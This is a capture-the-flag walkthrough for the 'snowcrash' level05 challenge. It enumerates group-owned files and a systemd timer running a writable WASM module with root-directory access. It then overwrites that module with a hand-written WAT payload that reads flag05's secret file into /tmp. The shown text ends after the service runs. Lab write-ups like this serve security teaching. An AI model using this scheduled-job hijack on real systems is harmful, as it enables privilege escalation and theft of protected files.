# LEVEL05

## 1. Investigation of the user 'level05' and Find all the files owned by the user 'flag05' and the group 'metaverse'.

```bash
level05@snowcrash:~$ id
uid=1006(level05) gid=1008(level05) groups=1008(level05),986(metaverse),1001(levelgroup)
level05@snowcrash:~$ find / -user flag05 2>/dev/null
/home/flag05
level05@snowcrash:~$ find / -group metaverse 2>/dev/null
/opt/snowcrash/level05
/opt/snowcrash/level05/metaverse.wasm
```

## 2. Check processes

```bash
level05@snowcrash:~$ systemctl list-timers --all --no-pager
...
Tue 2026-12-29 15:31:50 UTC           8s Tue 2026-12-29 15:31:20 UTC      21s ago metaverse.timer                metaverse.service
...
level05@snowcrash:~$ systemctl status metaverse.service 
○ metaverse.service - Metaverse WASM runtime (one-shot)
     Loaded: loaded (/etc/systemd/system/metaverse.service; static)
     Active: inactive (dead) since Tue 2026-12-29 15:36:29 UTC; 12s ago
TriggeredBy: ● metaverse.timer
    Process: 10962 ExecStart=/usr/local/bin/wasmtime --dir=/ /opt/snowcrash/level05/metaverse.wasm (code=exited, status=0/SUCCESS)
   Main PID: 10962 (code=exited, status=0/SUCCESS)
        CPU: 2ms
```

**Explanation:**
- `--dir=/`		: This executable file can access the directories under the root directory. And it is executed as flag05 user.

## 3. Check the permissions

```bash
level05@snowcrash:~$ ll /opt/snowcrash/level05/
total 16
drwxrwxr-x  2 root metaverse 4096 Jun  9  2026 ./
drwxr-xr-x 18 root root      4096 Jun  9  2026 ../
-rw-rw-r--  1 root metaverse  286 Jun  9  2026 metaverse.wasm
-rw-r--r--  1 root root       855 Jun  9  2026 metaverse.wat
```

## 4. Creat the exploit.wat

```bash
level05@snowcrash:~$ cat > /tmp/exploit.wat <<'EOF'
(module
  (import "wasi_snapshot_preview1" "path_open"
    (func $path_open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_read"
    (func $fd_read (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_write"
    (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "proc_exit"
    (func $proc_exit (param i32)))

  (memory (export "memory") 1)
  (data (i32.const 0)  "home/flag05/.flag")
  (data (i32.const 32) "tmp/level05_flag")

  (func $_start (export "_start")
    ;; open flag file for reading (rights_base = 2 = FD_READ)
    (drop (call $path_open
      (i32.const 3) (i32.const 1) (i32.const 0) (i32.const 17)
      (i32.const 0) (i64.const 2) (i64.const 2) (i32.const 0) (i32.const 64)))
    (i32.store (i32.const 80) (i32.const 256))
    (i32.store (i32.const 84) (i32.const 256))
    (drop (call $fd_read (i32.load (i32.const 64)) (i32.const 80) (i32.const 1) (i32.const 72)))
    ;; create output file (oflags 9 = CREAT|TRUNC, rights_base = 64 = FD_WRITE)
    (drop (call $path_open
      (i32.const 3) (i32.const 1) (i32.const 32) (i32.const 16)
      (i32.const 9) (i64.const 64) (i64.const 64) (i32.const 0) (i32.const 68)))
    (i32.store (i32.const 88) (i32.const 256))
    (i32.store (i32.const 92) (i32.load (i32.const 72)))
    (drop (call $fd_write (i32.load (i32.const 68)) (i32.const 88) (i32.const 1) (i32.const 76)))
    (call $proc_exit (i32.const 0)))
)
EOF
```

## 5. Compile it and check if it works

```bash
level05@snowcrash:~$ wat2wasm /tmp/exploit.wat -o /opt/snowcrash/level05/metaverse.wasm
level05@snowcrash:~$ systemctl status metaverse.service 
○ metaverse.service - Metaverse WASM runtime (one-shot)
     Loaded: loaded (/etc/systemd/system/metaverse.service; static)
     Active: inactive (dead) since Tue 2026-12-29 16:21:17 UTC; 2s ago
TriggeredBy: ● metaverse.timer
    Process: 14480 ExecStart=/usr/local/bin/wasmtime --dir=/ /opt/snowcrash/level05/metaverse.wasm (code=exited, status=0/SUCCESS)
   Main PID: 14480 (code=exited, status=0/SUCCESS)
        CPU: 3ms
```
